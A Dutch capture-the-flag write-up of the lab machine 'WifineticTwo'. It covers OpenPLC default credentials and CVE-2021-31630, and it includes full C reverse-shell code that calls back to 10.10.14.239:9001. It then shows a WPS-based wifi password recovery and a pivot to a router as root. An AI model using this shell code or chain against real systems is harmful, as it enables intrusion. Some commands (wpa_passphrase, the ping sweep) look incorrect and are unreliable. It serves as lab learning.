#import "/template.typ": article

#document(
  "/writeups/wifinetictwo.html",
  title: "WifineticTwo",
  date: datetime(year: 2024, month: 3, day: 22),
  keywords: ("linux", "medium"),
)[
  #show: article

  Een eerste call naar het ip geeft een error. Er draait dus niks op poort `80`.
  Nmap scan later en het lijkt erop dat poort `8080` wel open is en een
  webservice draait.

  Navigeren naar deze poort geeft een login pagina voor iets dat `OpenPLC` heet.
  Nog geen idee wat dit is. Snelle google later en dit lijkt een stukje legacy
  software dat niet meer supported is.

  De default credentials `openplc:openplc` lijken wel te werken. Daarnaast is er
  een RCE exploit: https://www.cvedetails.com/cve/CVE-2021-31630/ die mogelijk
  te gebruiken is.

  Via die CVE aan een C programma gekomen die we kunnen draaien in openplc en
  dit geeft ons een shell. De C code:

  ```C
  #include "ladder.h"
  #include <arpa/inet.h>
  #include <netinet/in.h>
  #include <stdio.h>
  #include <stdlib.h>
  #include <sys/socket.h>
  #include <sys/types.h>
  #include <unistd.h>

  int ignored_bool_inputs[] = {-1};
  int ignored_bool_outputs[] = {-1};
  int ignored_int_inputs[] = {-1};
  int ignored_int_outputs[] = {-1};

  void initCustomLayer() {}

  void updateCustomIn() {}

  void updateCustomOut() {
    int port = 9001;
    struct sockaddr_in revsockaddr;

    int sockt = socket(AF_INET, SOCK_STREAM, 0);
    revsockaddr.sin_family = AF_INET;
    revsockaddr.sin_port = htons(port);
    revsockaddr.sin_addr.s_addr = inet_addr("10.10.14.239");

    connect(sockt, (struct sockaddr *)&revsockaddr, sizeof(revsockaddr));
    dup2(sockt, 0);
    dup2(sockt, 1);
    dup2(sockt, 2);

    char *const argv[] = {"/bin/sh", NULL};
    execve("/bin/sh", argv, NULL);
  }
  ```

  = PrivEsc

  Het lijkt er op dat ik hier in een docker container of iets dergelijks zit. In
  de `/root/` folder is in ieder geval de user flag te vinden.

  #quote[Meerdere dingen geprobeerd rondom container escape en ik kom nergens]

  `ifconfig` Toont een wlan0 interface en de box heet `wifinetictwo`. Waarom
  heeft mijn box een wifi connectie? Dit is interessant om uit te zoeken.

  #quote[Een hele tijd en vele resets later]

  Het ging toch wel om het wifi network. Ik heb via een proxy reaver
  geïnstalleerd maar dit leverde niks op. Een `oneshot` script van github geeft
  wel resultaat en hiermee weet ik gelijk het wachtwoord voor het wifi netwerk:
  `NoWWEDoKnowWhaTisReal123!`

  Met deze informatie is het mogelijk om een wifi verbinding in te stellen met
  de volgende commands:

  ```bash
  wpa_passphrase "NoWWEDoKnowWhaTisReal123!" > conf
  wpa_supplicant -B -i wlan0 -c ./conf

  # Haal ip op
  ifconfig wlan0 192.168.1.69 netmask 255.255.255.0

  # Zoek andere hosts
  seq 1 254 | xargs ping -c 1 {} | grep "bytes from"
  ```

  Daarna een enumeratie gedaan en hiermee vind ik op het interne netwerk een
  pagina voor de router configuratie. Hierbinnen is het mogelijk om ook eigen
  SSH keys te uploaden en eenmaal gedaan heb ik SSH toegang tot `192.168.1.1`.
  En ook toegang tot de root flag.
]
